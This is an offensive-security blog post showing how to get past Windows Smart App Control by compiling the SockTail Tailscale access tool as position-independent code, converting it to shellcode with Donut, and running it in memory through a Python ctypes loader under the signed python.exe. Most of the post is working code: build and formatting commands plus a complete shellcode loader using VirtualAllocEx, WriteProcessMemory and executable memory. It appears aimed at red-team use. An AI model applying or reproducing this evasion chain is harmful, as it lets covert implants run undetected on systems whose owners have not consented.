---
layout: post
title:  "Bypassing Smart App Control With Python For SockTail Execution"
date:   2026-12-18 21:36:00 +0000
categories: OffSec
tags: [offsec, code-execution-injection]
---

# Resources

- [Converting Your Go Bins To Shellcode And Using Them In C](https://www.redteam.cafe/red-team/golang/converting-your-go-bins-to-shellcode-and-using-them-in-c)
- [Evading Defender with Python and Meterpreter Shellcode - Infosecfacts](https://infosecfacts.github.io/content/Evading%20Defender%20with%20Python%20and%20Meterpreter%20Shellcode:%20Part%201.html#finding-a-simple-shellcode-loader-to-get-started)


# Prerequisites

- A tailnet
- A tailscale auth key \(generate in admin console\)
- A machine to install socktail on

# Process

1. First we will be moving Python onto the box.
2. We will buid socktail from source as a PIE.
3. We will use Donut to create Python PIC. 
4. We will use Infosecfact's Python shell code loader to create a standalone loader.


# Why This Works

python.exe is signed by an Authenticode code-signing certificate issued to the Python Software Foundation which is trusted by default on Windows, because it chains directly to a root certificate included in the Microsoft Trusted Root Program. When SAC sees python executed it validates that it is a binary trusted by Microsoft. I'm not sure that socktail makes win API calls which are considered particularly malicous + suspicious by most EDRs, so Windows and EDRs just see Python, a signed exe trusted by Microsoft, spawning no child processes unsigned / untrusted by Microsoft, making fairly uninteresting API calls. I used embedded Python for my PoC as installation via msi was bloked. If you cannot run the python binary at all then sorry you might have to find another way around this. 



# Building SockTail PIC

To convert SockTail to position independent code, we will need to clone the repo, and figure out how the make file is building it.

Thanks to Shantanu Khandelwal for his post highlighting that Go 1.15 released the `buildmode` flag with the `pie` value building PIC. 

After the Makefile analysis, I came up with this PowerShell script for Windows.

```
git clone https://github.com/Yeeb1/SockTail.git
cd SockTail

$STVERSION = git describe --tags --always --dirty
$STDATE = (Get-Date).ToUniversalTime().ToString("yyyy-MM-dd_HH:mm:ss")
$STKEY = go run obfuscator/obfuscate_key_hex.go "tskey-auth-xxxxxxxxxxxxxxxxx-xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx"

$STLDFLAGS = "-s -w -X main.version=$STVERSION -X main.buildTime=$STDATE -X main.buildTimeObfuscatedKey=$STKEY"

$env:CGO_ENABLED = "0"

Remove-Item -Recurse -Force dist\
go clean

go build -buildmode=pie -ldflags "$STLDFLAGS" -o SockTail-PIE.exe
```


Now we will use Donut to generate the shell code 64-bit shellcode with python formatting: 
```
.\donut.exe  -a 2 -f 5 -i .\SockTail-PIE.exe -o .\SockTail-PIE.py
```


# Testing The Loader

We will use the loader kindly provided to everyone [here](https://infosecfacts.github.io/content/Evading%20Defender%20with%20Python%20and%20Meterpreter%20Shellcode:%20Part%201.html#finding-a-simple-shellcode-loader-to-get-started) by Infosecfacts


Donut doesn't exactly generate the shellcode as needed. Run the following in PowerShell to sort out the formatting:

```
 (Get-Content .\SockTail-PIE.py -Raw) -replace '"\s*\r?\n\s*buff?\s*\+=\s*"', '' -replace '\bbuf\s*=\s*"', 'buf = b"' | Set-Content .\SockTail-PIE-Formatted.py -NoNewline
```

Within the SockTail-PIE-Formatted.py file, append:

```
import ctypes
import threading
from ctypes import wintypes

MEM_COMMIT = 0x1000
PAGE_EXECUTE_READWRITE = 0x40
```

and prepend:

```
# Define functions from kernerl32.dll
kernel32 = ctypes.windll.kernel32
kernel32.GetCurrentProcess.restype = wintypes.HANDLE
kernel32.VirtualAllocEx.argtypes = [wintypes.HANDLE, wintypes.LPVOID, ctypes.c_size_t, wintypes.DWORD, wintypes.DWORD]
kernel32.VirtualAllocEx.restype = wintypes.LPVOID
kernel32.WriteProcessMemory.argtypes = [wintypes.HANDLE, wintypes.LPVOID, wintypes.LPCVOID, ctypes.c_size_t, ctypes.POINTER(ctypes.c_size_t)]
kernel32.WriteProcessMemory.restype = wintypes.BOOL

def ThreadFunction(lpParameter):
    current_process = kernel32.GetCurrentProcess()

    # Allocate memory with `VirtualAllocEx`
    sc_memory = kernel32.VirtualAllocEx(current_process, None, len(buf), MEM_COMMIT, PAGE_EXECUTE_READWRITE)
    bytes_written = ctypes.c_size_t(0)

    # Copy raw shellcode with `WriteProcessMemory`
    kernel32.WriteProcessMemory(current_process, sc_memory,ctypes.c_char_p(buf),len(buf),ctypes.byref(bytes_written))

    # Execute shellcode in memory by casting the address to a function pointer with `CFUNCTYPE`
    shell_func = ctypes.CFUNCTYPE(None)(sc_memory)
    shell_func()

    return 1

def Run():
    thread = threading.Thread(target=ThreadFunction, args=(None,))
    thread.start()

if __name__ == "__main__":
    Run()
```


Finally run:


```
python.exe .\SockTail-PIE-Formatted.py 
```
